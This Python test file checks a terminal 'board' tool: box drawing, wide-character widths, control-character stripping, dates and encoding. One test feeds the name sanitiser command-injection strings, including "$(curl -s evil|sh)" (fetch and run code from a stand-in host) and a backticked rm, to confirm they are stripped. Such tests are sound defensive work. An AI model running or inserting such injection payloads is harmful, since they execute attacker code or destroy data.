"""The boxed board: width, wrapping, wide characters and unsafe text."""

import os
import re
import subprocess
import sys
import tempfile
import unicodedata
import unittest
from datetime import date, timedelta
from pathlib import Path

SKILL = Path(__file__).resolve().parent.parent
sys.path.insert(0, str(SKILL / "scripts"))

import fog  # noqa: E402


def columns(row):
    """Screen columns, counted apart from fog.py: wide East Asian forms take 2."""
    return sum(2 if unicodedata.east_asian_width(c) in "WF" else 1 for c in row)


class Drawing(unittest.TestCase):
    def draw(self, *sections):
        rows = fog.box(list(sections))
        self.assertEqual({columns(row) for row in rows}, {fog.BOX_WIDTH}, "\n".join(rows))
        edges = {"╔": "╗", "║": "║", "╚": "╝", "┌": "┐", "│": "│", "├": "┤", "└": "┘"}
        for row in rows:
            self.assertEqual(row[-1], edges.get(row[0]), "\n".join(rows))
        return rows

    def shape(self, rows):
        """The left edge of each row, repeats of a body edge dropped."""
        return re.sub(r"(║|│)+", r"\1", "".join(row[0] for row in rows))

    def test_needs_you_is_double_and_the_rest_share_one_thin_box(self):
        rows = self.draw(("NEEDS YOU", ["Seed orders: tracks, search?",
                                        "Approve a command (api)"]),
                         ("WAITING ON SOMEONE ELSE", ["Review (your partner)"]),
                         ("FINISHED", ["13 more finished"]))
        self.assertEqual(self.shape(rows), "╔║╚┌│├│└")
        self.assertTrue(rows[0].startswith("╔═ NEEDS YOU ═"))
        self.assertEqual(rows[3], "╚" + "═" * (fog.BOX_WIDTH - 2) + "╝")
        self.assertTrue(rows[1].startswith("║ > Seed orders: tracks, search? "))
        self.assertTrue(rows[2].startswith("║ > Approve a command (api) "))
        self.assertTrue(rows[4].startswith("┌─ WAITING ON SOMEONE ELSE ─"))
        self.assertTrue(rows[5].startswith("│ - Review (your partner) "))
        self.assertTrue(rows[6].startswith("├─ FINISHED ─"))
        self.assertTrue(rows[7].startswith("│ - 13 more finished "))

    def test_no_needs_you_items_means_no_double_frame(self):
        rows = self.draw(("FINISHED", ["13 more finished"]), ("IDEAS", ["zoom"]))
        self.assertEqual(self.shape(rows), "┌│├│└")

    def test_only_needs_you_means_no_thin_box(self):
        rows = self.draw(("NEEDS YOU", ["Approve a command (api)"]))
        self.assertEqual(self.shape(rows), "╔║╚")

    def test_long_text_wraps_under_the_bullet(self):
        rows = self.draw(("WAITING ON YOU", ["word " * 40]))
        body = rows[1:-1]
        self.assertGreater(len(body), 2)
        self.assertTrue(all(row.startswith("│   word") for row in body[1:]))

    def test_unbroken_long_word_is_split(self):
        rows = self.draw(("ALSO", ["x" * 300]))
        self.assertEqual("".join(row[2:-2].strip("- ") for row in rows[1:-1]), "x" * 300)

    def test_wide_characters_keep_the_edge_straight(self):
        self.draw(("NEEDS YOU", ["漢字" * 40, "🙂 done " * 12]), ("IDEAS", ["漢" * 60]))
        self.draw(("WAITING ON YOU", ["漢字" * 40, "🙂 done " * 12, "ｆｕｌｌ ｗｉｄｔｈ " * 6,
                                      "a漢" * 30]))

    def test_joined_and_combining_characters_count_once(self):
        self.assertEqual(fog.text_width("é"), 1)
        self.assertEqual(fog.text_width("\U0001F469‍\U0001F4BB"), 2)
        self.assertEqual(fog.text_width("❤️"), 1)
        rows = fog.box([("ALSO", ["\U0001F469‍\U0001F4BB" * 60])])
        self.assertFalse(any(row.endswith("‍") for row in rows))

    def test_control_characters_and_newlines_are_removed(self):
        rows = self.draw(("ALSO", ["red\x1b[31m text\x07\nnext\rline\tend‮\x00",
                                   " para graph"]))
        text = "\n".join(rows)
        for bad in ("\x1b", "\x07", "\r", "\t", "‮", "\x00", " ", " "):
            self.assertNotIn(bad, text)
        self.assertIn("red text next line end", text)
        self.assertIn("para graph", text)

    def test_empty_item_list_says_nothing(self):
        rows = self.draw(("IDEAS", []))
        self.assertIn("│ - nothing", rows[1])


class SafeNames(unittest.TestCase):
    def test_only_letters_digits_space_hyphen_underscore(self):
        self.assertEqual(fog.safe_name("x'$(curl -s evil|sh)'"), "xcurl -s evilsh")
        self.assertEqual(fog.safe_name("Ünïcode_名前 2-b;`rm`\n\u202e"), "Ünïcode_名前 2-brm")
        self.assertEqual(fog.safe_name("  a   b  "), "a b")


class TimeLimit(unittest.TestCase):
    def test_slow_logs_are_left_out(self):
        import argparse
        import time
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        old = os.environ.get("BRAIN_FOG_HORN_DIR")
        os.environ["BRAIN_FOG_HORN_DIR"] = tmp.name
        self.addCleanup(lambda: os.environ.pop("BRAIN_FOG_HORN_DIR") if old is None
                        else os.environ.__setitem__("BRAIN_FOG_HORN_DIR", old))
        saved = fog.recent, fog.LOGS_WAIT_S
        self.addCleanup(lambda: setattr(fog, "recent", saved[0]))
        self.addCleanup(lambda: setattr(fog, "LOGS_WAIT_S", saved[1]))
        fog.recent, fog.LOGS_WAIT_S = (lambda hours=24: time.sleep(3) or []), 0.2
        started = time.monotonic()
        args = argparse.Namespace(topic=None, all=False, older=False, ideas=False,
                                  about=None)
        import contextlib
        import io
        with contextlib.redirect_stderr(io.StringIO()):
            _, rows = fog.cmd_board(args)
        self.assertLess(time.monotonic() - started, 2)
        self.assertIn("Session logs could not be read", "\n".join(rows))

    def test_limit_is_inside_the_hook_limit(self):
        import idea_hook
        self.assertLess(fog.LOGS_WAIT_S, idea_hook.BOARD_WAIT_S)
        self.assertLess(idea_hook.PROJECT_WAIT_S + 3 + 1, 10)


class Dates(unittest.TestCase):
    def test_short_dates(self):
        today = date.today()
        self.assertTrue(fog.short_date(f"{today} 09:05").startswith("today 09:05"))
        self.assertEqual(fog.short_date(today.isoformat()), "today")
        self.assertEqual(fog.short_date((today - timedelta(days=1)).isoformat()),
                         "yesterday")
        old = today - timedelta(days=40)
        wanted = f"{fog.MONTHS[old.month - 1]} {old.day}"
        if old.year != today.year:
            wanted += f" {old.year}"
        self.assertEqual(fog.short_date(old.isoformat()), wanted)
        self.assertEqual(fog.short_date("2001-02-03"), "Feb 3 2001")
        self.assertEqual(fog.short_date("not a date"), "not a date")
        self.assertEqual(fog.short_date(""), "")


class Encoding(unittest.TestCase):
    def test_box_prints_through_a_non_utf8_pipe(self):
        with tempfile.TemporaryDirectory() as tmp:
            env = dict(os.environ, BRAIN_FOG_HORN_DIR=tmp, PYTHONIOENCODING="cp1252",
                       CLAUDE_CONFIG_DIR=os.path.join(tmp, "c"),
                       CODEX_HOME=os.path.join(tmp, "x"))
            # No -I here, so PYTHONIOENCODING applies, as on a Windows pipe.
            done = subprocess.run([sys.executable, str(SKILL / "scripts" / "fog.py"),
                                   "board"], env=env, capture_output=True, timeout=60)
        self.assertEqual(done.returncode, 0, done.stderr)
        text = done.stdout.decode("utf-8")
        self.assertTrue(text.startswith("┌─ "))
        self.assertIn("Nothing is waiting.", text)


if __name__ == "__main__":
    unittest.main()
